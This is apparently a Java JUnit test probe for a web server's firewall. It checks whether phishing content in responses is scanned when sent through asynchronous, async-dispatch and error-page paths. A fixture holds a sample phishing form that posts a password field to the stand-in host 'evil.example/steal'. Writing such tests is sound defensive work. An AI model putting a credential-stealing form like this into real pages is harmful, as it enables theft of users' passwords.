package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.IOException;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;

import jakarta.servlet.AsyncContext;
import jakarta.servlet.ServletRegistration;
import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.core.lifecycle.LifecycleState;

/**
 * R9-D5 独立只读横切审查探针（不修改生产代码）。
 *
 * <p>候选：WAF 响应侧扫描只挂在 {@code WafValve} 的同步 {@code next()} 返回之后；async 响应体、
 * async dispatch 目标、错误页/异常路径的响应体在 {@code afterResponse} 执行时尚未产生/未经过 WAF 阀，
 * 因此 {@code waf.response.enabled=true} 的响应规则/钓鱼检测被绕过。用同步同内容 servlet 作对照（应 403）。</p>
 */
class R9FixWafAsyncErrorScanTest {

    @TempDir
    Path tempDir;

    private OwcServer server;
    private HttpClient http;

    static final String PHISH = "<html><body><form method=\"post\" action=\"https://evil.example/steal\">"
            + "<input name=\"pwd\"></form></body></html>";

    public static class SyncPhishServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write(PHISH);
        }
    }

    /** 异步（start）后写同一钓鱼响应。 */
    public static class AsyncPhishServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            AsyncContext ac = req.startAsync();
            ac.start(() -> {
                try {
                    Thread.sleep(300);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                }
                try {
                    resp.setContentType("text/html;charset=UTF-8");
                    resp.getWriter().write(PHISH);
                } catch (IOException e) {
                    // ignore
                }
                ac.complete();
            });
        }
    }

    /** 异步线程 dispatch 到另一个 servlet 写钓鱼响应。 */
    public static class AsyncDispatchPhishServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            AsyncContext ac = req.startAsync();
            ac.start(() -> {
                try {
                    Thread.sleep(300);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                }
                ac.dispatch("/asyncphish-target");
            });
        }
    }

    public static class AsyncPhishTargetServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write(PHISH);
        }
    }

    /** sendError(404) → 容器 error-page 写钓鱼响应。 */
    public static class SendError404Servlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.sendError(404, "nope");
        }
    }

    public static class ErrPhishPageServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write(PHISH);
        }
    }

    /** 抛异常 → 容器 500 error-page 写钓鱼响应。 */
    public static class ThrowServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) {
            throw new IllegalStateException("boom");
        }
    }

    public static class Err500PhishPageServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write(PHISH);
        }
    }

    @AfterEach
    void tearDown() throws Exception {
        if (server != null) {
            if (server.getState() == LifecycleState.STARTED) {
                server.stop();
            }
            if (server.getState() != LifecycleState.DESTROYED) {
                server.destroy();
            }
            server = null;
        }
        http = null;
    }

    private void start(String mode) throws Exception {
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, "{ \"waf\": { \"enabled\": true, \"mode\": \"" + mode + "\", \"anomalyThreshold\": 4,"
                + " \"response\": { \"enabled\": true, \"crs\": true, \"phishing\": true } } }",
                StandardCharsets.UTF_8);
        server = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("syncphish", SyncPhishServlet.class).addMapping("/syncphish");
                    ServletRegistration.Dynamic a = ctx.addServlet("asyncphish", AsyncPhishServlet.class);
                    a.setAsyncSupported(true);
                    a.addMapping("/asyncphish");
                    ServletRegistration.Dynamic ad =
                            ctx.addServlet("asyncdispatch", AsyncDispatchPhishServlet.class);
                    ad.setAsyncSupported(true);
                    ad.addMapping("/asyncdispatch");
                    ctx.addServlet("asyncphish-target", AsyncPhishTargetServlet.class)
                            .addMapping("/asyncphish-target");
                    ctx.addServlet("senderr", SendError404Servlet.class).addMapping("/senderr");
                    ctx.addServlet("errphish", ErrPhishPageServlet.class).addMapping("/errphish");
                    ctx.addServlet("thrower", ThrowServlet.class).addMapping("/thrower");
                    ctx.addServlet("err500phish", Err500PhishPageServlet.class).addMapping("/err500phish");
                })
                .context(std -> {
                    std.addErrorPage(404, "/errphish");
                    std.addErrorPage(500, "/err500phish");
                })
                .start();
        http = HttpClient.newBuilder().version(HttpClient.Version.HTTP_1_1)
                .connectTimeout(Duration.ofSeconds(5)).build();
    }

    private HttpResponse<String> get(String path) throws Exception {
        return http.send(HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + server.port() + path))
                .timeout(Duration.ofSeconds(20)).GET().build(), HttpResponse.BodyHandlers.ofString());
    }

    @Test
    void wafResponseScanCoversSyncButMissesAsyncAndErrorPaths() throws Exception {
        start("block");
        HttpResponse<String> sync = get("/syncphish");
        System.out.println("[R9-D5] sync: status=" + sync.statusCode() + " waf=" + sync.headers().firstValue("x-owc-waf").orElse("-")
                + " containsPhish=" + sync.body().contains("evil.example") + " len=" + sync.body().length());
        assertThat(sync.statusCode()).as("control: synchronous response with phishing form must be blocked")
                .isEqualTo(403);

        HttpResponse<String> async = get("/asyncphish");
        System.out.println("[R9-D5] async-start: status=" + async.statusCode()
                + " waf=" + async.headers().firstValue("x-owc-waf").orElse("-")
                + " containsPhish=" + async.body().contains("evil.example") + " len=" + async.body().length());
        boolean asyncScanned = async.statusCode() == 403;

        HttpResponse<String> asyncDispatch = get("/asyncdispatch");
        System.out.println("[R9-D5] async-dispatch: status=" + asyncDispatch.statusCode()
                + " waf=" + asyncDispatch.headers().firstValue("x-owc-waf").orElse("-")
                + " containsPhish=" + asyncDispatch.body().contains("evil.example")
                + " len=" + asyncDispatch.body().length());
        boolean asyncDispatchScanned = asyncDispatch.statusCode() == 403;

        HttpResponse<String> err404 = get("/senderr");
        System.out.println("[R9-D5] error-page-404: status=" + err404.statusCode()
                + " waf=" + err404.headers().firstValue("x-owc-waf").orElse("-")
                + " containsPhish=" + err404.body().contains("evil.example") + " len=" + err404.body().length());
        boolean err404Scanned = err404.statusCode() == 403;

        HttpResponse<String> err500 = get("/thrower");
        System.out.println("[R9-D5] error-page-500: status=" + err500.statusCode()
                + " waf=" + err500.headers().firstValue("x-owc-waf").orElse("-")
                + " containsPhish=" + err500.body().contains("evil.example") + " len=" + err500.body().length());
        boolean err500Scanned = err500.statusCode() == 403;
        System.out.println("[R9-D5] SUMMARY syncBlocked=" + (sync.statusCode() == 403)
                + " asyncScanned=" + asyncScanned + " asyncDispatchScanned=" + asyncDispatchScanned
                + " err404Scanned=" + err404Scanned + " err500Scanned=" + err500Scanned);
        assertThat(asyncScanned).as("async response body must be scanned by WAF response rules").isTrue();
        assertThat(asyncDispatchScanned).as("async dispatch target body must be scanned").isTrue();
        assertThat(err404Scanned).as("404 error-page body must be scanned by WAF response rules").isTrue();
        assertThat(err500Scanned).as("500 error-page body must be scanned by WAF response rules").isTrue();
    }

    @Test
    void detectModeMarksAsyncAndErrorResponsesWithHeaders() throws Exception {
        start("detect");
        // sync
        HttpResponse<String> sync = get("/syncphish");
        assertThat(sync.statusCode()).isEqualTo(200);
        assertThat(sync.headers().firstValue("x-owc-waf")).contains("detected");
        assertThat(sync.headers().firstValue("x-owc-request-id")).isPresent();
        assertThat(sync.body()).contains("evil.example");
        // async-start
        HttpResponse<String> async = get("/asyncphish");
        assertThat(async.statusCode()).isEqualTo(200);
        assertThat(async.headers().firstValue("x-owc-waf")).contains("detected");
        assertThat(async.headers().firstValue("x-owc-request-id")).isPresent();
        assertThat(async.body()).contains("evil.example");
        // async-dispatch
        HttpResponse<String> ad = get("/asyncdispatch");
        assertThat(ad.statusCode()).isEqualTo(200);
        assertThat(ad.headers().firstValue("x-owc-waf")).contains("detected");
        assertThat(ad.body()).contains("evil.example");
        // error-page 404
        HttpResponse<String> e404 = get("/senderr");
        assertThat(e404.statusCode()).isEqualTo(404);
        assertThat(e404.headers().firstValue("x-owc-waf")).contains("detected");
        assertThat(e404.headers().firstValue("x-owc-request-id")).isPresent();
        assertThat(e404.body()).contains("evil.example");
        // error-page 500
        HttpResponse<String> e500 = get("/thrower");
        assertThat(e500.statusCode()).isEqualTo(500);
        assertThat(e500.headers().firstValue("x-owc-waf")).contains("detected");
        assertThat(e500.body()).contains("evil.example");
    }

    @Test
    void blockModeErrorPageWithDefaultErrorBodyIsStillScanned() throws Exception {
        // 无自定义 error-page 的默认错误体（sendError 文本）路径同样经过提交前扫描；不应被异常路径跳过。
        start("block");
        HttpResponse<String> sync = get("/syncphish");
        assertThat(sync.statusCode()).isEqualTo(403);
        assertThat(sync.body()).doesNotContain("evil.example");
        HttpResponse<String> e404 = get("/senderr");
        assertThat(e404.statusCode()).as("error-page body phish is blocked to 403").isEqualTo(403);
        assertThat(e404.headers().firstValue("x-owc-waf")).contains("blocked");
        assertThat(e404.body()).doesNotContain("evil.example");
    }
}
